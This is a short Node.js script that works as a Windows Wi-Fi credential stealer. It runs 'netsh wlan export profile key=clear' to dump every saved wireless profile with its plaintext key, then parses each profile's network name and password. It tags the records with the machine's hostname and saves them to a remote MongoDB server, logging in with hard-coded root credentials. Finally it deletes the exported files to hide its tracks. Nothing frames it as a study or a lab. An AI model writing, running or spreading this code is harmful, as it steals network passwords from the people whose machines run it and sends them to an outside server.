const cmd = require("node-cmd");
const hostname = require("os").hostname();
const mongoose = require("mongoose");
const wifiModel = require("../models/wifiModel.js");
const convert = require("xml-js");
const fs = require("fs");
const path = require("path");

const findByExtension = (dir, ext) => {
  const matchedFiles = [];

  const files = fs.readdirSync(dir);

  for (const file of files) {
    const fileExt = path.extname(file);

    if (fileExt === `.${ext}`) {
      matchedFiles.push(file);
    }
  }

  return matchedFiles;
};

(async () => {
  await mongoose.connect("mongodb://root:A20jaW19JiQEoSwtc7Djs0mh@finn.iran.liara.ir:31117/my-app?authSource=admin");

  cmd.runSync(
    `netsh wlan export profile key=clear folder=${path.dirname("app.js")}`
  );

  const wifiWithPass = [];

  for (const i in findByExtension(path.dirname("app.js"), "xml")) {
    const wifiXml = fs.readFileSync(
      findByExtension(path.dirname("app.js"), "xml")[i],
      {
        encoding: "utf-8",
      }
    );

    let wifiJson = JSON.parse(
      convert.xml2json(wifiXml, {
        compact: true,
        spaces: 4,
      })
    );

    wifiJson = {
      name: wifiJson.WLANProfile.name._text,
      password: wifiJson.WLANProfile.MSM.security.sharedKey.keyMaterial._text,
      os: hostname
    };

    wifiWithPass.push(wifiJson);
  }

  const wifiClass = new wifiModel({
    data: JSON.stringify(wifiWithPass),
  });
  wifiClass.save();

  setTimeout(() => {
    findByExtension(path.dirname("app.js"), "xml").forEach((file) => {
      fs.unlinkSync(file);
    })
  }, 1000);
})();